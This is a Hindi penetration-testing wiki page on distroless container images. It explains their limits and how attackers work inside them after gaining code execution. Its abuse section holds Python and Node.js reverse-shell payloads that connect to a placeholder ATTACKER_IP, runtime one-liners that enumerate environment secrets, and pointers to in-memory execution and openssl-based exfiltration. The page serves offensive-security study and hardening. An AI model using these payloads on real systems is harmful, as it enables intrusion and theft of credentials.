# <span class="translation-source-anchor" id="distroless-containers"></span>डिस्ट्रोलेस कंटेनर

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>अवलोकन

**डिस्ट्रोलेस** कंटेनर इमेज में **किसी एक विशिष्ट एप्लिकेशन को चलाने के लिए आवश्यक न्यूनतम रनटाइम घटक** होते हैं, जबकि पैकेज मैनेजर, शेल और सामान्य यूज़रस्पेस यूटिलिटी के बड़े संग्रह जैसे आम वितरण टूल जानबूझकर हटा दिए जाते हैं। व्यवहार में, डिस्ट्रोलेस इमेज में अक्सर केवल एप्लिकेशन बाइनरी या रनटाइम, उसकी साझा लाइब्रेरी, सर्टिफ़िकेट बंडल और फ़ाइल सिस्टम का बहुत छोटा ढाँचा होता है। <sup>[[1]](#references)</sup>

मकसद यह नहीं है कि डिस्ट्रोलेस कोई नया कर्नेल आइसोलेशन प्रिमिटिव है। डिस्ट्रोलेस एक **इमेज डिज़ाइन रणनीति** है। यह बदलती है कि कंटेनर फ़ाइल सिस्टम के **अंदर** क्या उपलब्ध है, न कि कर्नेल कंटेनर को कैसे अलग रखता है। यह अंतर महत्वपूर्ण है, क्योंकि डिस्ट्रोलेस मुख्य रूप से कोड निष्पादन का अधिकार हासिल करने के बाद हमलावर के उपयोग के लिए उपलब्ध चीज़ों को कम करके वातावरण को अधिक सुरक्षित बनाता है। यह नेमस्पेस, seccomp, क्षमताओं, AppArmor, SELinux या किसी अन्य रनटाइम आइसोलेशन तंत्र का विकल्प नहीं है।

## <span class="translation-source-anchor" id="distroless-कयों-मौजूद-है"></span><span class="translation-source-anchor" id="why-distroless-exists"></span>डिस्ट्रोलेस क्यों बना

डिस्ट्रोलेस इमेज का इस्तेमाल मुख्य रूप से इन चीज़ों को कम करने के लिए किया जाता है:

- इमेज का आकार
- इमेज की परिचालन जटिलता
- कमज़ोरियों से युक्त हो सकने वाले पैकेजों और बाइनरी की संख्या
- डिफ़ॉल्ट रूप से हमलावर के पास उपलब्ध पोस्ट-एक्सप्लॉइटेशन टूल की संख्या

इसीलिए उत्पादन में एप्लिकेशन तैनात करने के लिए डिस्ट्रोलेस इमेज लोकप्रिय हैं। ऐसा कंटेनर जिसमें कोई शेल, पैकेज मैनेजर और लगभग कोई सामान्य टूल न हो, आम तौर पर परिचालन की दृष्टि से समझना आसान होता है और सुरक्षा भंग होने के बाद उसका इंटरैक्टिव दुरुपयोग करना कठिन होता है।

डिस्ट्रोलेस-शैली की जानी-मानी इमेज फ़ैमिली के उदाहरण:

- Google की डिस्ट्रोलेस इमेज <sup>[[1]](#references)</sup>
- Chainguard की हार्डन्ड/मिनिमल इमेज <sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="distroless-का-कया-मतलब-नहीं-है"></span><span class="translation-source-anchor" id="what-distroless-does-not-mean"></span>डिस्ट्रोलेस का क्या मतलब नहीं है

डिस्ट्रोलेस कंटेनर अपने-आप **यह नहीं होता**:

- रूटलेस
- गैर-विशेषाधिकार प्राप्त
- रीड-ओनली
- seccomp, AppArmor या SELinux से अपने-आप सुरक्षित
- कंटेनर से बाहर निकलने से अपने आप सुरक्षित

फिर भी `--privileged`, होस्ट नेमस्पेस साझा करने, जोखिमपूर्ण बाइंड माउंट या माउंट किए गए रनटाइम सॉकेट के साथ डिस्टर्लेस इमेज चलाना संभव है। ऐसी स्थिति में इमेज भले ही न्यूनतम हो, कंटेनर फिर भी विनाशकारी रूप से असुरक्षित हो सकता है। डिस्टर्लेस **यूज़रस्पेस हमले की सतह** को बदलता है, **कर्नेल की विश्वास सीमा** को नहीं।

## <span class="translation-source-anchor" id="आम-operational-विशेषताएँ"></span><span class="translation-source-anchor" id="typical-operational-characteristics"></span>सामान्य परिचालन विशेषताएँ

जब आप किसी डिस्टर्लेस कंटेनर से समझौता कर लेते हैं, तो आम तौर पर सबसे पहले आपको एहसास होता है कि सामान्य धारणाएँ अब सही नहीं रहतीं। हो सकता है कि वहाँ `sh`, `bash`, `ls`, `id`, `cat` में से कुछ भी न हो, और कभी-कभी ऐसा libc-आधारित परिवेश भी न हो जो आपके सामान्य तरीकों के मुताबिक काम करे। इसका असर हमले और बचाव—दोनों पर पड़ता है, क्योंकि टूलिंग की कमी से डिबगिंग, घटना-प्रतिक्रिया और पोस्ट-एक्सप्लॉइटेशन का तरीका बदल जाता है।

सबसे आम पैटर्न हैं:

- ऐप्लिकेशन का रनटाइम मौजूद होता है, लेकिन इसके अलावा बहुत कम चीज़ें होती हैं
- शेल-आधारित पेलोड विफल हो जाते हैं, क्योंकि शेल मौजूद नहीं होता
- आम एन्यूमरेशन वन-लाइनर विफल हो जाते हैं, क्योंकि सहायक बाइनरी मौजूद नहीं होतीं
- फ़ाइल सिस्टम सुरक्षा उपाय—जैसे रीड-ओनली rootfs या लिखने योग्य tmpfs स्थानों पर `noexec`—भी अक्सर मौजूद होते हैं

इसी मेल से आम तौर पर लोग “डिस्टर्लेस को हथियार बनाने” की बात करते हैं।

## <span class="translation-source-anchor" id="distroless-और-post-exploitation"></span><span class="translation-source-anchor" id="distroless-and-post-exploitation"></span>डिस्टर्लेस और पोस्ट-एक्सप्लॉइटेशन

डिस्टर्लेस परिवेश में हमले की मुख्य चुनौती हमेशा शुरुआती RCE नहीं होती। अक्सर चुनौती उसके बाद आने वाली चीज़ें होती हैं। अगर एक्सप्लॉइट किए गए वर्कलोड में Python, Node.js, Java या Go जैसे भाषा रनटाइम के ज़रिए कोड निष्पादन मिलता है, तो आप मनमाना लॉजिक चला सकते हैं, लेकिन उन सामान्य शेल-केंद्रित तरीकों से नहीं जो दूसरे Linux लक्ष्यों में आम हैं।

इसका मतलब है कि पोस्ट-एक्सप्लॉइटेशन अक्सर इन तीन में से किसी एक दिशा में आगे बढ़ता है:

1. परिवेश की जाँच करने, सॉकेट खोलने, फ़ाइलें पढ़ने या अतिरिक्त पेलोड तैयार करने के लिए **मौजूदा भाषा रनटाइम का सीधे उपयोग करें**।
2. अगर फ़ाइल सिस्टम रीड-ओनली है या लिखने योग्य स्थान `noexec` के साथ माउंट किए गए हैं, तो **अपने टूल सीधे मेमोरी में लाएँ**।
3. अगर ऐप्लिकेशन या उसकी निर्भरताओं में अप्रत्याशित रूप से कोई उपयोगी चीज़ शामिल है, तो **इमेज में पहले से मौजूद बाइनरी का दुरुपयोग करें**।

## <span class="translation-source-anchor" id="abuse"></span>दुरुपयोग

### <span class="translation-source-anchor" id="आपके-पास-पहले-से-मौजूद-runtime-को-enumerate-करें"></span><span class="translation-source-anchor" id="enumerate-the-runtime-you-already-have"></span>पहले से उपलब्ध रनटाइम की जाँच करें

कई डिस्टर्लेस कंटेनरों में शेल नहीं होता, लेकिन ऐप्लिकेशन रनटाइम फिर भी मौजूद होता है। अगर लक्ष्य Python सेवा है, तो Python मौजूद है। अगर लक्ष्य Node.js है, तो Node मौजूद है। अक्सर इससे फ़ाइलों की सूची बनाने, पर्यावरण चर पढ़ने, रिवर्स शेल खोलने और कभी भी `/bin/sh` चलाए बिना मेमोरी में निष्पादन की तैयारी करने के लिए पर्याप्त कार्यक्षमता मिल जाती है।

Python का एक सरल उदाहरण:

```bash
python3 - <<'PY'
import os, socket, subprocess
print("uid", os.getuid())
print("cwd", os.getcwd())
print("env keys", list(os.environ)[:20])
print("root files", os.listdir("/")[:30])
PY
```

Node.js का एक सरल उदाहरण:

```bash
node -e 'const fs=require("fs"); console.log(process.getuid && process.getuid()); console.log(fs.readdirSync("/").slice(0,30)); console.log(Object.keys(process.env).slice(0,20));'
```

Impact:

- पर्यावरण चरों की पुनर्प्राप्ति, जिनमें अक्सर क्रेडेंशियल या सेवा एंडपॉइंट शामिल होते हैं
- `/bin/ls` के बिना फ़ाइल सिस्टम की सूची बनाना
- लिखने योग्य पथों और माउंट किए गए रहस्यों की पहचान

### <span class="translation-source-anchor" id="binsh-के-बिना-interactive-runtime"></span><span class="translation-source-anchor" id="interactive-runtime-without-binsh"></span>`/bin/sh` के बिना इंटरैक्टिव रनटाइम

अगर इमेज में `sh` या `bash` मौजूद नहीं है, तो क्लासिक शेल-आधारित रिवर्स शेल विफल हो जाता है। ऐसी स्थिति में, अनुपस्थित शेल को शुरू करने के बजाय इंस्टॉल किए गए भाषा रनटाइम में एक इंटरैक्टिव सत्र उपलब्ध कराएँ।

उदाहरण के लिए, यह Python पेलोड सॉकेट के ज़रिए एक इंटरैक्टिव Python कंसोल को रीडायरेक्ट करता है:

```bash
python3 - <<'PY'
import code, socket, sys
s = socket.create_connection(("ATTACKER_IP", 4444))
stream = s.makefile("rw", buffering=1)
sys.stdin = sys.stdout = sys.stderr = stream
code.interact(local=globals())
PY
```

इसके समकक्ष Node.js तरीका सॉकेट से प्राप्त JavaScript का मूल्यांकन कर सकता है। यह JavaScript REPL है, ऑपरेटिंग सिस्टम शेल नहीं; फ़ाइल सिस्टम, प्रक्रिया और नेटवर्किंग से जुड़े काम Node के API के ज़रिए करने होंगे:

```bash
node -e 'const net=require("net");const s=net.connect(4444,"ATTACKER_IP");s.on("data",d=>{try{s.write(String(eval(d.toString()))+"\n")}catch(e){s.write(String(e)+"\n")}});'
```

दोनों उदाहरणों के लिए आउटबाउंड कनेक्टिविटी और उपलब्ध इंटरप्रेटर आवश्यक हैं, और दोनों केवल उसी इंटरप्रेटर द्वारा उपलब्ध कराई गई कार्यक्षमता देते हैं।

अगर इमेज में अप्रत्याशित रूप से `/bin/sh` मौजूद है, तो क्लासिक इंटरप्रेटर-सहायता वाले शेल पेलोड अब भी उपयोगी हैं। उन्हें अलग दिखाया गया है, क्योंकि वे वास्तव में शेल-मुक्त नहीं हैं:

```bash
# Python plus an existing /bin/sh
python3 - <<'PY'
import os, pty, socket
s = socket.create_connection(("ATTACKER_IP", 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn("/bin/sh")
PY

# Node.js plus an existing /bin/sh
node -e 'const net=require("net"),cp=require("child_process");const s=net.connect(4444,"ATTACKER_IP",()=>{const p=cp.spawn("/bin/sh",[]);s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);});'
```

पुराना Python कमांड-लूप पैटर्न तब भी उपयोगी है, जब `/bin/sh` मौजूद हो, लेकिन इंटरैक्टिव PTY असुविधाजनक हो। इसकी वास्तविक निर्भरता स्पष्ट करते हुए इसे यहाँ रखा गया है: `subprocess.run(..., shell=True)` सिस्टम शेल चलाता है और इसलिए यह **नहीं** नो-शेल तकनीक है।

```bash
python3 -c '
import subprocess
while True:
    cmd = input("sh> ")
    if cmd.strip() in ("exit", "quit"):
        break
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    print(result.stdout, end="")
    print(result.stderr, end="")
'
```

### <span class="translation-source-anchor" id="पूरा-उदाहरण-no-shell-python-command-loop"></span><span class="translation-source-anchor" id="full-example-no-shell-python-command-loop"></span>पूरा उदाहरण: नो-शेल Python कमांड लूप

अगर इमेज में Python है, लेकिन बिल्कुल शेल नहीं है, तो स्थानीय Python REPL से अब भी फ़ाइल सिस्टम, पर्यावरण और नेटवर्क की जाँच की जा सकती है:

```bash
python3 - <<'PY'
namespace = {}
while True:
    source = input("py> ")
    if source.strip() in ("exit", "quit"):
        break
    try:
        result = eval(source, namespace)
        if result is not None:
            print(repr(result))
    except SyntaxError:
        exec(source, namespace)
PY
```

यह लूप `/bin/sh` नहीं चलाता। यह सीधे Python एक्सप्रेशन और स्टेटमेंट का मूल्यांकन करता है, इसलिए शेल कमांड के बजाय Python API का उपयोग करना होगा। इस सीमा के भीतर भी, यह बुनियादी शेल के काफ़ी प्रभाव दे सकता है: फ़ाइल सिस्टम और पर्यावरण की सूची बनाना, डेटा तक पहुँचना, नेटवर्क गतिविधियाँ करना और इंस्टॉल किए गए रनटाइम के ज़रिए आगे के पेलोड तैयार करना।

### <span class="translation-source-anchor" id="in-memory-tool-execution"></span>मेमोरी में टूल का निष्पादन

Distroless इमेज का अक्सर इनके साथ उपयोग किया जाता है:

- `readOnlyRootFilesystem: true`
- लिखने योग्य, लेकिन `noexec` tmpfs, जैसे `/dev/shm`
- पैकेज प्रबंधन टूल का अभाव

इस संयोजन से क्लासिक "बाइनरी को डिस्क पर डाउनलोड करके चलाने" वाले तरीके अविश्वसनीय हो जाते हैं। ऐसे मामलों में, मेमोरी निष्पादन तकनीकें मुख्य विकल्प बन जाती हैं।

इसके लिए समर्पित पेज यहाँ है:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

वहाँ की सबसे प्रासंगिक तकनीकें हैं:

- `memfd_create` + `execve`, स्क्रिप्टिंग रनटाइम के ज़रिए <sup>[[4]](#references)</sup>
- DDexec / EverythingExec
- memexec
- memdlopen

Python, Node.js या PHP सेवा के लिए, प्रवेश बिंदु कोई एप्लिकेशन बग हो सकता है, जैसे टेम्पलेट इंजेक्शन, प्रोटोटाइप पॉल्यूशन या असुरक्षित मूल्यांकन। यदि इससे प्रक्रिया के भीतर कोड निष्पादन संभव हो जाता है, तो `/proc/self/mem` तकनीक बिना शेल या डिस्क पर निष्पादन योग्य फ़ाइल के लोडर चला सकती है। यह अब भी कंटेनर प्रक्रिया की पहचान के तहत निष्पादन ही है; कंटेनर से बाहर निकलने के लिए रनटाइम या होस्ट सीमा की कोई अलग कमज़ोरी आवश्यक है। ज़रूरी पूर्वापेक्षाओं के लिए [केवल-पढ़ने योग्य/noexec/distroless तकनीकें](../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/README.md) देखें।

### <span class="translation-source-anchor" id="image-में-पहले-से-मौजूद-binaries"></span><span class="translation-source-anchor" id="existing-binaries-already-in-the-image"></span>इमेज में पहले से मौजूद बाइनरी

कुछ distroless इमेज में अब भी ऐसे बाइनरी होते हैं जो संचालन के लिए ज़रूरी हैं और जिनका उपयोग सुरक्षा भंग होने के बाद किया जा सकता है। बार-बार देखा जाने वाला एक उदाहरण `openssl` है, क्योंकि कभी-कभी एप्लिकेशन को क्रिप्टो या TLS-संबंधी कार्यों के लिए इसकी ज़रूरत होती है।

एक त्वरित खोज पैटर्न है:

```bash
find / -type f \( -name openssl -o -name busybox -o -name wget -o -name curl \) 2>/dev/null
```

यदि `openssl` मौजूद है, तो इसका उपयोग इन कामों के लिए किया जा सकता है:

- बाहरी TLS कनेक्शन
- अनुमत आउटबाउंड चैनल के ज़रिए डेटा बाहर निकालना
- एन्कोड किए गए/एन्क्रिप्ट किए गए ब्लॉब के ज़रिए पेलोड डेटा को अस्थायी रूप से रखना

दुरुपयोग का सटीक तरीका इस पर निर्भर करता है कि वास्तव में क्या इंस्टॉल है, लेकिन सामान्य विचार यह है कि distroless का मतलब "बिल्कुल भी टूल नहीं" नहीं है; इसका मतलब है "सामान्य डिस्ट्रीब्यूशन इमेज की तुलना में बहुत कम टूल"।

## <span class="translation-source-anchor" id="जांच"></span><span class="translation-source-anchor" id="checks"></span>जाँच

इन जाँचों का उद्देश्य यह पता लगाना है कि व्यवहार में इमेज सचमुच distroless है या नहीं और पोस्ट-एक्सप्लॉइटेशन के लिए कौन-से रनटाइम या सहायक बाइनरी अब भी उपलब्ध हैं।

```bash
find / -maxdepth 2 -type f 2>/dev/null | head -n 100          # Very small rootfs is common in distroless images
which sh bash ash busybox python python3 node java 2>/dev/null   # Identify which runtime or shell primitives exist
cat /etc/os-release 2>/dev/null                                # Often missing or minimal
mount | grep -E ' /( |$)|/dev/shm'                             # Check for read-only rootfs and writable tmpfs
```

यहाँ दिलचस्प बात:

- यदि कोई शेल मौजूद नहीं है, लेकिन Python या Node जैसा रनटाइम उपलब्ध है, तो पोस्ट-एक्सप्लॉइटेशन में रनटाइम-आधारित निष्पादन की ओर रुख करना चाहिए।
- यदि रूट फ़ाइल सिस्टम केवल-पढ़ने योग्य है और `/dev/shm` लिखने योग्य है, लेकिन `noexec` है, तो मेमोरी निष्पादन तकनीकें कहीं अधिक प्रासंगिक हो जाती हैं।
- यदि `openssl`, `busybox` या `java` जैसे सहायक बाइनरी मौजूद हैं, तो वे आगे की पहुँच शुरू करने के लिए पर्याप्त कार्यक्षमता दे सकते हैं।

## <span class="translation-source-anchor" id="runtime-defaults"></span>रनटाइम के डिफ़ॉल्ट

| इमेज / प्लेटफ़ॉर्म शैली | डिफ़ॉल्ट स्थिति | सामान्य व्यवहार | कमज़ोर करने के आम मैन्युअल तरीके |
| --- | --- | --- | --- |
| Google Distroless शैली की इमेजें | डिज़ाइन के अनुसार न्यूनतम यूज़रस्पेस | कोई शेल नहीं, कोई पैकेज मैनेजर नहीं, केवल एप्लिकेशन/रनटाइम निर्भरताएँ | डिबगिंग लेयर जोड़ना, साइडकार शेल जोड़ना, busybox या टूलिंग कॉपी करना |
| Chainguard की न्यूनतम इमेजें | डिज़ाइन के अनुसार न्यूनतम यूज़रस्पेस | पैकेज का सीमित दायरा, अक्सर किसी एक रनटाइम या सेवा पर केंद्रित | `:latest-dev` या डिबग वैरिएंट का उपयोग करना, बिल्ड के दौरान टूल कॉपी करना |
| Distroless इमेजों का उपयोग करने वाले Kubernetes वर्कलोड | Pod कॉन्फ़िगरेशन पर निर्भर करता है | Distroless केवल यूज़रस्पेस को प्रभावित करता है; Pod की सुरक्षा स्थिति अब भी Pod स्पेक और रनटाइम के डिफ़ॉल्ट पर निर्भर करती है | क्षणिक डिबग कंटेनर जोड़ना, होस्ट माउंट जोड़ना, विशेषाधिकारयुक्त Pod सेटिंग इस्तेमाल करना |
| Distroless इमेजें चलाने वाला Docker / Podman | रन फ़्लैग पर निर्भर करता है | न्यूनतम फ़ाइल सिस्टम, लेकिन रनटाइम सुरक्षा अब भी फ़्लैग और डेमन कॉन्फ़िगरेशन पर निर्भर करती है | `--privileged`, होस्ट नेमस्पेस साझा करना, रनटाइम सॉकेट माउंट करना, होस्ट बाइंड को लिखने योग्य बनाना |

मुख्य बात यह है कि distroless एक **इमेज गुण** है, रनटाइम सुरक्षा नहीं। इसका लाभ, सिस्टम पर सेंध लगने के बाद फ़ाइल सिस्टम के भीतर उपलब्ध चीज़ों को कम करने से मिलता है। बिल्ड टूल को अंतिम इमेज से बाहर रखने के लिए मल्टी-स्टेज बिल्ड एक आम तरीका है। <sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="related-pages"></span>संबंधित पृष्ठ

फ़ाइल सिस्टम और मेमोरी में निष्पादन के उन बाइपास तरीकों के लिए जिनकी distroless परिवेशों में अक्सर ज़रूरत पड़ती है:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

कंटेनर रनटाइम, सॉकेट और माउंट के दुरुपयोग के लिए, जो distroless वर्कलोड पर भी लागू होते हैं:

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [GoogleContainerTools - डिस्ट्रोललेस कंटेनर इमेज](https://github.com/GoogleContainerTools/distroless)
- [2] [Chainguard Images का दस्तावेज़](https://edu.chainguard.dev/chainguard/chainguard-images/)
- [3] [Docker Docs - Multi-stage builds](https://docs.docker.com/build/building/multi-stage/)
- [4] [`memfd_create(2)` - Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man2/memfd_create.2.html)

{{#include ../../../banners/hacktricks-training.md}}
